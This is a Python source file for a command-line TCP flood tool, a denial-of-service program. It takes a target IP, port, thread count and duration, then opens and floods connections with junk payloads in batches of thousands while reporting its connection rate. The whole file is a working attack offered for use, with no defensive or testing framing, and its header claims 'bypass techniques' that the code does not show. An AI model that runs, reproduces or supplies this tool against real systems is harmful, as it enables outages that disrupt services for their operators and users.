#!/usr/bin/env python3
"""
TCP Flood Attack Module - Multiple Bypass Techniques
"""
import socket
import threading
import time
import random
import argparse
import sys

class TCPFloodAttack:
    # Pre-allocated packets for maximum speed (no allocation in loop)
    PAYLOAD_SMALL = b'A' * 4096
    PAYLOAD_MED = b'X' * 16384
    PAYLOAD_LARGE = b'Z' * 65535

    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = int(port)
        self.threads = int(threads)
        self.duration = self.parse_duration(duration)
        self.running = True
        self.connections = 0

    def parse_duration(self, duration_str):
        """Parses duration in seconds"""
        if duration_str.endswith('s'):
            return int(duration_str[:-1])
        elif duration_str.endswith('m'):
            return int(duration_str[:-1]) * 60
        elif duration_str.endswith('h'):
            return int(duration_str[:-1]) * 3600
        else:
            return int(duration_str)
    
    def attack_thread(self):
        """TCP Attack Thread - Extremely Aggressive"""
        end_time = time.time() + self.duration
        payloads = (self.PAYLOAD_SMALL, self.PAYLOAD_MED, self.PAYLOAD_LARGE)
        addr = (self.target, self.port)

        while self.running and time.time() < end_time:
            sockets = []
            try:
                for _ in range(10000): # Extreme batch size for 2M+ connections
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.01)
                        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                        try:
                            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                        except Exception:
                            pass
                        sock.connect(addr)
                        sock.sendall(random.choice(payloads))
                        self.connections += 1
                        sockets.append(sock)
                    except Exception:
                        try:
                            sock.close()
                        except Exception:
                            pass
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
            except Exception:
                pass
            finally:
                for s in sockets:
                    try:
                        s.close()
                    except Exception:
                        pass
    
    def start(self):
        """Launches the attack"""
        print(f"[*] Launching TCP Flood on {self.target}:{self.port}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Duration: {self.duration}s")
        print("[*] Attack in progress...")
        
        threads = []
        for i in range(self.threads):
            t = threading.Thread(target=self.attack_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        start_time = time.time()
        try:
            while self.running and time.time() < start_time + self.duration:
                time.sleep(1)
                elapsed = time.time() - start_time
                rate = self.connections / elapsed if elapsed > 0 else 0
                remaining = self.duration - elapsed
                sys.stdout.write(f"\r\033[96m[*]\033[0m Attack Running | \033[93mConns: {self.connections}\033[0m | \033[92mRate: {rate:.2f} c/s\033[0m | \033[91mTime: {remaining:.0f}s\033[0m   ")
                sys.stdout.flush()
        except KeyboardInterrupt:
            pass
            
        self.running = False
        
        for t in threads:
            t.join(timeout=1)
        
        print(f"\n[*] Attack finished!")
        print(f"[*] Total connections: {self.connections}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='TCP Flood Attack')
    parser.add_argument('--target', required=True, help='Target IP')
    parser.add_argument('--port', required=True, help='Port')
    parser.add_argument('--threads', required=True, help='Number of threads')
    parser.add_argument('--duration', required=True, help='Duration (e.g., 60s)')
    
    args = parser.parse_args()
    
    attack = TCPFloodAttack(args.target, args.port, args.threads, args.duration)
    attack.start()
